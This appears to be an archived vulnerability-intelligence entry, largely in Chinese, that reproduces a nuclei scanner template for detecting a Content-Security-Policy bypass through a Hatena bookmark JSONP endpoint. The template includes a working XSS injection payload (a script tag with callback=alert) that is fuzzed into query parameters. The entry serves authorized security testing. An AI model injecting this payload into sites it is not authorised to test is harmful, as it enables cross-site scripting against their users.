---
title: 'hatenaapis-bookmark-csp-bypass: Content-Security-Policy Bypass - Hatena APIs Bookmark'
cve: ''
severity: 中危
type: ''
vendor: ''
product: hatenaapis-bookmark-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/hatenaapis-bookmark-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/DAa4Z6p22o__cEQ20ZIeFMDJEVJz_UEKSlbpbuLOoE7bUCwbKhVW1dRUgMSbybtIPTJ_ge6xzcOurEkAPeP5R_Fdtoyrows2Stex1xGAuEkxIFVJrbC0YnuDUOczUetvlQ
references:
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://b.hatena.ne.jp/entry/s/zenn.dev/mo_ri_regen/articles/content-security-policy
- https://issues.chromium.org/40077444
- https://socradar.io/csp-bypass-unveiled-the-hidden-threat-of-bookmarklets/
---

# hatenaapis-bookmark-csp-bypass: Content-Security-Policy Bypass - Hatena APIs Bookmark

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DAa4Z6p22o__cEQ20ZIeFMDJEVJz_UEKSlbpbuLOoE7bUCwbKhVW1dRUgMSbybtIPTJ_ge6xzcOurEkAPeP5R_Fdtoyrows2Stex1xGAuEkxIFVJrbC0YnuDUOczUetvlQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：hatenaapis-bookmark-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: hatenaapis-bookmark-csp-bypass

info:
  name: Content-Security-Policy Bypass - Hatena APIs Bookmark
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,hatenaapis-bookmark,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "hatenaapis.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: hatenaapis_bookmark_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://bookmark.hatenaapis.com/count/entry?url=x&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "hatenaapis_bookmark_csp_xss == true"
# digest: 4b0a00483046022100a14ec884e06e0ce77b343bf305fb939a689bd26d2f5b048bd65351f89f2f05bb0221008e4810533407487c7d6b4dec3fd729e6916140e5df87184e430c2a3cf0f55f7d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hatenaapis-bookmark-csp-bypass-content-security-policy-bypass-hatena-apis-bookmark.yaml`](../../pocs/2025/2025_hatenaapis-bookmark-csp-bypass-content-security-policy-bypass-hatena-apis-bookmark.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/hatenaapis-bookmark-csp-bypass.yaml
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://b.hatena.ne.jp/entry/s/zenn.dev/mo_ri_regen/articles/content-security-policy
- https://issues.chromium.org/40077444
- https://socradar.io/csp-bypass-unveiled-the-hidden-threat-of-bookmarklets/
